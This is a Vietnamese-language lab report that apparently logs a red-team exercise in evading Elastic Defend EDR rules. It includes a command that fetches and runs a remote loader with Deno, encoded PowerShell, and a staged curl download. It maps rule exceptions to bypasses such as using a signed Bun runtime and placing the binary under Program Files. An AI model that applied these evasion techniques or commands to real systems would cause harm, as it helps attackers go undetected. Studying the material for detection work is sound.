# S7 — Quá trình thử né rule Elastic (Elastic Defend), 2026-12-27

EDR trên nạn nhân: Elastic Agent/Defend 9.4.5, policy `elastic-defend-endpoints`. Đã đổi `windows.malware.mode`
từ *prevent* → *detect* để HFS không bị xoá; behavior + memory protection vẫn bật.
Rule đối chiếu từ repo `elastic/protections-artifacts` (`behavior/rules/windows/*.toml`) và alert thực tế trên host
`desktop-a0iftcs`. Rule.id lấy từ alert.

## 1. Bảng tổng

| # | Rule (rule.id) | Điều kiện chính (theo TOML) | Lần chạm thực tế | Hành động | Kết quả |
|---|---|---|---|---|---|
| 1 | Suspicious PowerShell Execution (65784f6e-247a-466b-bbfb-cd92024f7e82) | `process.name: powershell.exe` + parent không ngoại lệ + command line không nằm allowlist | 12:33:58Z (chế độ `--ps`: `powershell -enc "echo [S]; whoami; …"`) | bỏ PowerShell; chạy lệnh bằng `cmd /c` truyền qua tham số URL `cmd` | không tái diễn (chỉ 1 alert PS trong cửa sổ) |
| 2 | Suspicious PowerShell Execution via Windows Scripts (3899dd3b-f31a-4634-8467-55326cd87597) | `powershell/pwsh` có cha `wscript/mshta/node` hoặc con cháu của chúng | không chạm | không dùng PowerShell | n/a |
| 3 | Suspicious JavaScript Execution via Deno (ff18d24b-2ba6-4691-a17f-75c4380d0965) | `process.name: deno.exe` (hoặc chữ ký Deno Land) + command line chứa `*http*` / `*eval(*` / `*javascript*base64*` / `*javascript*import*`; có action `kill_process` | **11:28Z: 7 lần** (`deno.exe run --allow-net --allow-ffi http://192.168.100.1:8080/loader.js`) | đổi runtime sang **Bun** v1.5.0 (`bun.exe` Authenticode: DigiCert / Codeblog CORP) | **7 alert** (11:28:50–11:28:57Z, `event.type: ["info","allowed"]`); Bun: repo không có rule Windows tương đương |
| 4 | Shellcode API behavior from a signed module (947ad28a-98de-49cc-988b-fef69785585a) | API `VirtualAlloc`/`VirtualProtect` + behavior shellcode, final module "Unbacked", provenance có chữ ký trusted, và **không** thuộc `protection_provenance_path: "c:\program files\*", "c:\program files (x86)\*"` | 12:34:58Z (bun ở `C:\Users\windows\bun.exe`) | chuyển bun.exe vào `C:\Program Files\Bun\bun.exe` rồi chạy lại (cần admin; token HFS không ghi được Program Files) | alert này **hết** ở lần 12:39 (chỉ còn memory_signature) |
| 5 | Windows.Trojan.Generic (9997489c-4e22-4df1-90cb-dd098ca26505) | memory signature scan (`event.code: memory_signature`) trên shellcode trong RAM | 12:35:01Z, 12:39:45Z, 12:51:49Z | chưa né | vẫn báo; `event.type: ["info","start","allowed"]` → detect, không chặn (C2 vẫn ESTABLISHED) |
| 6 | Library Loaded via a CallBack Function (fae9f554-d3bc-4d48-8863-54d0dd68db54) | behavior — thư viện được nạp qua callback | 12:51:47Z | chưa né | còn |
| 7 | Execution from Suspicious Stack Trailing Bytes (0a26ccb6-41b9-418d-9314-854aadcb1fba) | behavior — chuỗi call stack có trailing bytes lạ | 12:51:47Z | chưa né | còn |
| 8 | Shellcode Execution via a CallBack Function (defense_evasion_shellcode_execution_via_a_callback_function.toml) | API VirtualAlloc… + callback (có `kernel32.dll!EnumUILanguages*` trong danh sách) **và** module cuối không tin cậy/không có chữ ký | không chạm | dùng Bun **ký số** (trusted) | không bắn (theo điều kiện rule) |
| 9 | Unbacked Shellcode from Unsigned Module; Shellcode behavior from unusual memory | đòi module/chứng thư không tin cậy (hoặc loại trừ chữ ký trusted non-Microsoft) | không chạm | Bun signed trusted | không bắn |
| 10 | Ingress Tool Transfer via CURL; curl piped to cmd/node | parent `cmd.exe` phải có command line chứa "curl" (hoặc pipe `curl … | cmd`) | không chạm | `curl` nằm trong `stage.bat` (parent cmd line là `cmd /c C:\…\stage.bat`), không pipe | không bắn |

Lưu ý #0 — trước kịch bản, khi còn dùng msf/meterpreter (unsigned, temp exe), EDR đã sinh nhiều alert
(UI Elastic hiển thị 147 Critical lúc 13:57 +07; **cả ngày 27/12: 265 alert** — 95 `Unbacked Shellcode from Unsigned Module`,
36 `Suspicious PowerShell Execution`, 28 `Windows API via a CallBack Function`, 10 `Windows.Trojan.Metasploit`, …).
Đó là lý do bỏ msf, chuyển sang PoC SSTI "sạch" + BYOSI. Deno (11:28Z) cũng đã chạy 7 lần → 7 alert
`Suspicious JavaScript Execution via Deno` → chuyển sang Bun.

## 2. Diễn biến theo thời gian (UTC, 2026-12-27)

| Giờ | Sự kiện |
|---|---|
| 11:28:44–11:28:56 | chạy `deno.exe` 7 lần (Loader Deno) — 7 alert **Suspicious JavaScript Execution via Deno** (11:28:50–11:28:57Z, allowed) |
| 12:29–12:33 | hoàn thiện PoC SSTI; thử cả chế độ `--ps` (powershell -enc) để so sánh |
| 12:33:58 | alert **Suspicious PowerShell Execution** → quyết định bỏ PowerShell, mặc định `cmd /c` |
| 12:34:53 | chạy `bun.exe` từ `C:\Users\windows\` |
| 12:34:58 | alert **Shellcode API behavior from a signed module** |
| 12:35:01 | alert **Windows.Trojan.Generic** (memory_signature) |
| 12:39:39 | chạy lại `bun.exe` từ `C:\Program Files\Bun\` (đã copy bằng quyền admin) |
| 12:39:45 | chỉ còn **Windows.Trojan.Generic**; rule signed-module không bắn |
| 12:51:46 | chạy lại lần nữa từ Program Files |
| 12:51:47 | thêm **Library Loaded via a CallBack Function** + **Execution from Suspicious Stack Trailing Bytes** |
| 12:51:49 | **Windows.Trojan.Generic** |

Bằng chứng chi tiết trong `s7-findings.md` §5 (7 alert) và §3–§4.

## 3. Trích điều kiện rule (ngắn)

**Suspicious PowerShell Execution** (65784f6e):

    process where event.action == "start" and process.name : "powershell.exe" and …
    not (process.parent.executable : (… exclude list …)) and
    not (process.args : ("RemoteSigned", "-ExecutionPolicy", "write-host") and …) and
    not process.command_line : (… allowlist …)

**Suspicious JavaScript Execution via Deno** (ff18d24b):

    process where event.action == "start" and
     (process.name : "deno.exe" or … or process.code_signature.subject_name == "Deno Land Inc.") and
     process.command_line : ("*javascript*base64*", "*eval(*", "*http*", "*javascript*import*")

**Shellcode API behavior from a signed module** (947ad28a):

    api where process.Ext.api.name in ("VirtualAlloc", "VirtualProtect") and
     … process.thread.Ext.call_stack_final_user_module.code_signature … trusted == true and
     not process.thread.Ext.call_stack_final_user_module.protection_provenance_path :
         ("c:\program files\*", "c:\program files (x86)\*") and …

## 4. Kết luận

- **Né được:** PowerShell (bỏ PS, plain `cmd /c`); Deno (đổi sang Bun — rule Deno chỉ nhắm deno.exe/command line;
  không có rule Windows tương ứng cho Bun); rule signed-module (đặt binary dưới `C:\Program Files\*` — đúng
  ngoại lệ của rule).
- **Không né được:** memory signature `Windows.Trojan.Generic` trên shellcode Demon (vẫn detect, không chặn);
  hai rule hành vi callback / stack trailing bytes xuất hiện ở lần 12:51.
- **Giới hạn:** token HFS không elevated → không tự chép được vào Program Files (phải có admin/pre-install);
  WSL NAT làm source IP trên VMnet2 là 192.168.100.1; hành vi trong bộ nhớ vẫn bị EDR thấy → không thể nói
  "BYOSI qua mặt EDR".
- **Hướng tiếp (chưa làm):** Demon build với sleep obfuscation (Ekko/Foliage/Zilean); đổi API gọi shellcode khỏi
  callback `EnumUILanguagesW`; hoặc chấp nhận alert (detect) và giữ câu chuyện "lớp mạng độc lập với agent".
